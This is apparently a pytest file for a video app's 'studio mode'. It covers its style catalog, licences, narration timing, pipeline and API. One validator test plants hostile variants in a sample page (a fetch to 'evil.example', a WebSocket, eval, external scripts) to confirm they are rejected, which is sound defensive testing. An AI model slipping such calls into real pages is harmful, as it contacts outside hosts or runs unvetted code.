"""Studio mode (studio.py, studio_audio.py): the copied style catalog, the safety check on Claude's scene page, the
narration windows, the project flow through the pipeline, the API and the sound. Claude and the voice are faked; the
tests that need Node.js and a browser run only where both exist."""
import json
import wave

import numpy as np
import pytest
from fastapi.testclient import TestClient
from PIL import Image

from motio import api, chrome, config, db, llm, pipeline, studio, studio_audio, tts

TOKEN = "test-token"
H = {"Authorization": f"Bearer {TOKEN}"}
has_node_chrome = bool(config.find("node") and chrome.find() and config.find("ffmpeg"))


def _narration(n: int = 8, words: int = 20) -> dict:
    return {"lines": [{"text": " ".join([f"mot{i}"] * words)} for i in range(n)], "title_fr": "Les pandas",
            "description": "Desc.", "hashtags": ["#Panda"]}


# ---------- the copied styles ----------
def test_catalog_holds_the_132_styles_in_8_collections():
    rows = [r for r in studio.catalog() if not r["guided"]]
    assert len(rows) == 132 and len({r["id"] for r in rows}) == 132
    assert len({r["collection"] for r in rows}) == 8
    assert all((studio.ASSETS / "styles" / r["id"] / "demo" / "index.html").is_file() for r in rows)
    heavy = {r["id"] for r in rows if r["heavy"]}
    assert 3 <= len(heavy) <= 8 and "vox-halftone" in heavy


def test_guided_styles_come_from_four_sources_with_their_licences():
    rows = studio.catalog()
    by = {k: [r for r in rows if r["source"] == k] for k in ("explainer-video", "lumreels", "lemo", "stickman")}
    assert [len(by[k]) for k in by] == [132, 163, 98, 18]
    assert len({r["id"] for r in rows}) == len(rows)
    assert all(r["guided"] for k in ("lumreels", "lemo", "stickman") for r in by[k])
    for r in by["lumreels"]:
        assert (studio.ASSETS / "guided" / r["guide"]).read_text("utf-8").strip()
    # Anthropic's character is not copied
    assert not any("clawd" in (r["title"] + r.get("description", "")).lower() for r in rows)
    assert "lemo-mascot-screencast" not in {r["id"] for r in rows}
    for lic in ("LICENSE-lumreels", "LICENSE-motion-skills", "LICENSE-stickman-video-director"):
        assert "MIT License" in (studio.ASSETS / lic).read_text("utf-8")
    assert studio.style("lumreels-001")["technique"]
    assert studio.preview("lumreels-001")


def test_lemo_style_text_is_not_copied():
    """Lemo-Opuscar's STYLE.md files are CC BY-NC: only the group and style names, with descriptions of our own."""
    for r in studio.catalog():
        if r["source"] == "lemo":
            assert r["guide"] is None and len(r["tagline"]) < 100
    assert not list((studio.ASSETS / "guided").glob("lemo*"))


def test_a_guided_style_is_written_from_its_description(monkeypatch):
    seen = {}
    monkeypatch.setattr(llm, "complete", lambda prompt, system, **kw: seen.update(p=prompt, s=system) or
                        "Voici :\n<!DOCTYPE html><html>x</html>")
    wins = [{"text": "Bonjour", "start": 0.25, "end": 2.0}]
    page = studio.adapt("lumreels-001", "Titre", "Trous noirs", wins, 8.0)
    assert page == "<!DOCTYPE html><html>x</html>"
    assert "STYLE DESCRIPTION" in seen["p"] and "black hole" in seen["p"].lower() and "ExplainerStage" in seen["p"]
    assert "Trous noirs" in seen["p"] and "[0.25–2.00] Bonjour" in seen["p"]
    assert "motion" in seen["s"].lower()  # the motion-skills playbooks ride along
    studio.adapt("lemo-ukiyo-e", "Titre", "Vagues", wins, 8.0)
    assert "design the look yourself" in seen["p"]


def test_unknown_and_heavy_styles_are_refused():
    with pytest.raises(ValueError, match="Unknown Studio style"):
        studio.style("nope")
    with pytest.raises(ValueError, match="too large"):
        studio.create("Pandas", 80, "vox-halftone")
    assert studio.preview("kinetic-stomp-drums") is None or studio.preview("kinetic-stomp-drums").is_file()


def test_no_promotion_or_tracking_links_were_copied():
    bad = ("renoise", "openspeaker", "utm_source", "utm_medium")
    for f in (studio.ASSETS / "knowledge").glob("*.md"):
        low = f.read_text(encoding="utf-8").lower()
        assert not [w for w in bad if w in low], f.name
    assert (studio.ASSETS / "LICENSE-explainer-video").is_file()


def test_every_demo_page_passes_the_safety_check_except_a_few():
    flagged = [r["id"] for r in studio.catalog() if not r["heavy"] and not r["guided"]
               and studio.validate((studio.ASSETS / "styles" / r["id"] / "demo" / "index.html").read_text("utf-8"))]
    assert len(flagged) <= 8, flagged  # a handful use external fonts or are very long: Claude rewrites the page anyway


# ---------- safety check ----------
GOOD = ("<!DOCTYPE html><html><body><script type=\"module\">import { ExplainerStage } from "
        "'/core/runtime/stage.js'; const s = new ExplainerStage({});</script></body></html>")


def test_validate_accepts_a_plain_page_and_refuses_the_dangerous_ones():
    assert studio.validate(GOOD) == []
    assert studio.validate("<html></html>")  # no ExplainerStage
    for bad in (GOOD.replace("const s", "fetch('http://evil.example/x'); const s"),
                GOOD.replace("const s", "const w = new WebSocket('ws://x'); const s"),
                GOOD.replace("const s", "eval('1'); const s"),
                GOOD.replace("<body>", "<body><script src=\"x.js\"></script>"),
                GOOD.replace("const s", "const r = Math.random(); const s"),
                GOOD.replace("'/core/runtime/stage.js'", "'https://cdn.example/x.js'"),
                GOOD + "x" * (studio.MAX_PAGE + 1)):
        assert studio.validate(bad), bad[:80]


def test_clean_page_drops_fences_and_words_around():
    assert studio._clean_page("Voici :\n```html\n<!DOCTYPE html><html>x</html>\n```\nVoilà") \
        == "<!DOCTYPE html><html>x</html>"


# ---------- timings ----------
def test_windows_follow_the_voice_with_the_speech_offset():
    plan = {"lines": [{"text": "Un"}, {"text": "Deux"}, {"text": "Trois"}]}
    nar = {"duration": 9.0, "lines": [{"start": 0.0, "end": 3.0}, {"start": 3.0, "end": 6.0}]}
    w = studio.windows(plan, nar, 9.6)
    assert [x["text"] for x in w] == ["Un", "Deux", "Trois"]
    assert w[0]["start"] == studio.SPEECH_OFFSET and w[1]["start"] == 3.0 + studio.SPEECH_OFFSET
    assert w[2]["end"] <= 9.6  # a line with no span runs to the end of the voice


def test_lines_for_gives_more_lines_to_longer_videos():
    assert studio.lines_for(70)[0] < studio.lines_for(90)[0] <= studio.lines_for(90)[1]


def test_pixel_stats_tell_blank_and_frozen_pictures(tmp_path):
    a, b = tmp_path / "a.png", tmp_path / "b.png"
    Image.new("RGB", (64, 64), (10, 10, 10)).save(a)
    Image.new("RGB", (64, 64), (10, 10, 10)).save(b)
    s = studio.pixel_stats([str(a), str(b)])
    assert s["min_std"] < studio.MIN_STD and s["max_motion"] < studio.MIN_MOTION
    img = Image.effect_noise((64, 64), 60).convert("RGB")
    img.save(b)
    s = studio.pixel_stats([str(a), str(b)])
    assert s["max_motion"] > studio.MIN_MOTION


# ---------- project ----------
def test_create_checks_topic_duration_and_style():
    with pytest.raises(ValueError, match="Enter a topic"):
        studio.create("  ")
    with pytest.raises(ValueError, match="70, 80 or 90"):
        studio.create("Pandas", 60)
    pid = studio.create("  Les   pandas ", 90, "infographics-flat-motion")
    p = db.get_project(pid)
    assert p["mode"] == "studio" and studio.is_studio(p)
    assert p["meta"]["topic"] == "Les pandas" and p["meta"]["studio"] == {"style": "infographics-flat-motion"}
    v = studio.view(p)
    assert v["style"] == "infographics-flat-motion" and v["collection"] and v["issues"] == []
    assert studio.view({"mode": "topic", "meta": {}}) is None


@pytest.fixture
def fake(monkeypatch):
    """Claude, the voice and the scene drawing are faked."""
    seen = {"prompts": [], "make": []}

    def ask_json(prompt, system, **kw):
        seen["prompts"].append((prompt, system))
        if prompt.startswith("Voici un script"):
            return _narration(8, 11)
        return _narration()

    def synthesize(lines, out_dir, voice=None):
        durs = [len(t.split()) * 0.4 for t in lines]
        starts = [sum(durs[:i]) for i in range(len(durs))]
        out_dir.mkdir(parents=True, exist_ok=True)
        (out_dir / "n.mp3").write_bytes(b"mp3")
        return {"audio": str(out_dir / "n.mp3"), "duration": sum(durs), "provider": "fake", "voice": "v",
                "lines": [{"start": a, "end": a + d} for a, d in zip(starts, durs, strict=True)]}

    def make(pid, plan, nar, out, step, **kw):
        seen["make"].append({"plan": plan, "kw": kw})
        (out / "final.mp4").write_bytes(b"v")
        (out / "thumb.jpg").write_bytes(b"t")
        return {"video": str(out / "final.mp4"), "thumb": str(out / "thumb.jpg"), "wide": None,
                "duration": nar["duration"] + 0.6, "pieces": len(plan["lines"]), "captions": 8, "issues": []}

    monkeypatch.setattr(llm, "ask_json", ask_json)
    monkeypatch.setattr(tts, "synthesize", synthesize)
    monkeypatch.setattr(studio, "make", make)
    monkeypatch.setattr(studio, "choose", lambda topic: "kinetic-stomp-drums")
    return seen


def test_a_studio_project_runs_script_voice_and_scenes_with_no_sources(fake):
    pid = studio.create("Les pandas de Chengdu", 80, "infographics-flat-motion")
    pipeline.produce(pid)
    p = db.get_project(pid)
    assert p["status"] == "done", p["log"]
    assert not p["meta"].get("sources")
    assert len(fake["make"]) == 1
    kw = fake["make"][0]["kw"]
    assert kw["style_id"] == "infographics-flat-motion" and kw["topic"] == "Les pandas de Chengdu"
    assert kw["min_total"] == pipeline.MIN_SECONDS
    out = config.PROJECTS / str(pid)
    sources = (out / "sources.txt").read_text(encoding="utf-8")
    assert "http" not in sources
    assert "Voix off générée par IA." in (out / "post.txt").read_text(encoding="utf-8")


def test_choose_falls_back_when_claude_names_no_style(monkeypatch):
    monkeypatch.setattr(llm, "ask_json", lambda *a, **k: {"style": "does-not-exist"})
    assert studio.choose("Pandas") == "infographics-flat-motion"
    monkeypatch.setattr(llm, "ask_json", lambda *a, **k: {"style": "kinetic-stomp-drums"})
    assert studio.choose("Pandas") == "kinetic-stomp-drums"


def test_claude_picks_a_style_when_none_is_chosen(fake):
    pid = studio.create("Le café dans le monde", 80)
    assert db.get_project(pid)["meta"]["studio"] == {"style": None}
    pipeline.produce(pid)
    p = db.get_project(pid)
    assert p["status"] == "done", p["log"]
    assert p["meta"]["studio"]["style"] in {s["id"] for s in studio.catalog() if not s["heavy"]}


# ---------- API ----------
@pytest.fixture
def client(fake, monkeypatch):
    monkeypatch.setattr(studio, "ready", lambda: (True, ""))
    with TestClient(api.create_app(TOKEN)) as c:
        yield c


def test_api_lists_the_styles_and_starts_a_video(client, fake):
    assert client.get("/api/studio/styles").status_code == 401
    r = client.get("/api/studio/styles", headers=H).json()
    assert len(r["styles"]) == 411 and len(r["collections"]) == 28 and r["ready"] is True
    assert {x["source"] for x in r["styles"]} == {"explainer-video", "lumreels", "lemo", "stickman"}
    assert client.post("/api/studio", headers=H, json={"topic": "", "duration": 80}).status_code == 400
    assert client.post("/api/studio", headers=H, json={"topic": "Pandas", "style": "x"}).status_code == 400
    r = client.post("/api/studio", headers=H, json={"topic": "Les pandas", "style": "infographics-flat-motion"})
    assert r.status_code == 202
    pid = r.json()["project_id"]
    p = client.get(f"/api/projects/{pid}", headers=H).json()
    assert p["studio"]["style"] == "infographics-flat-motion"


def test_api_says_what_is_missing_instead_of_starting(fake, monkeypatch):
    monkeypatch.setattr(studio, "ready", lambda: (False, "Node.js is not installed"))
    with TestClient(api.create_app(TOKEN)) as c:
        r = c.post("/api/studio", headers=H, json={"topic": "Pandas"})
        assert r.status_code == 409 and "Node.js" in r.json()["detail"]
        assert c.get("/api/studio/styles", headers=H).json()["ready"] is False


# ---------- sound ----------
def test_every_sound_effect_and_bed_is_made():
    assert len(studio_audio.SFX_NAMES) == 14 and len(studio_audio.BGM_STYLES) == 6
    for name in studio_audio.SFX_NAMES:
        x = studio_audio.synth_sfx(name)
        assert x.ndim == 2 and x.shape[1] == 2 and np.isfinite(x).all() and np.abs(x).max() > 0
    bed = studio_audio.synth_bgm(studio_audio.BGM_STYLES[0], 3.0)
    assert bed.shape[0] >= int(3.0 * studio_audio.SR) - 2


@pytest.mark.skipif(not config.find("ffmpeg"), reason="needs FFmpeg")
def test_master_mixes_voice_bed_and_effects_to_the_target_length(tmp_path):
    sr = studio_audio.SR
    t = np.arange(int(2 * sr)) / sr
    voice = tmp_path / "v.wav"
    with wave.open(str(voice), "wb") as w:
        w.setnchannels(1)
        w.setsampwidth(2)
        w.setframerate(sr)
        w.writeframes((np.sin(2 * np.pi * 220 * t) * 12000).astype("<i2").tobytes())
    out = tmp_path / "mix.wav"
    studio_audio.master(4.0, out, studio_audio.BGM_STYLES[0], -22.0,
                        [{"t": 0.5, "sfx": studio_audio.SFX_NAMES[0], "gain": -12, "pan": 0}], voice, 0.25)
    with wave.open(str(out), "rb") as w:
        assert w.getframerate() == sr and w.getnchannels() == 2
        assert abs(w.getnframes() / sr - 4.0) < 0.1


# ---------- the real scripts (Node.js + a browser) ----------
@pytest.mark.skipif(not has_node_chrome, reason="needs Node.js, a browser and FFmpeg")
def test_the_copied_style_pages_play_through_the_layout_check_and_the_renderer(tmp_path, monkeypatch):
    """One 2D style, end to end through Node: the layout check on its own demo page, then a 3 s clip."""
    monkeypatch.setenv("MOTIO_CHROME", str(chrome.find()))
    w = studio.work()
    rel = "styles/kinetic-stomp-drums/demo/index.html"
    assert isinstance(studio.check(rel, ("9:16",), tmp_path / "shots"), list)  # the report may list real issues
    assert len(list((tmp_path / "shots").glob("*.jpg"))) >= 3
    out = tmp_path / "clip.mp4"
    res = studio.draw(rel, out, "9:16", None, duration=2)
    assert out.is_file() and out.stat().st_size > 1000 and res.get("duration") == 2
    assert (w / "node_modules" / "three").exists()
    json.dumps(res)
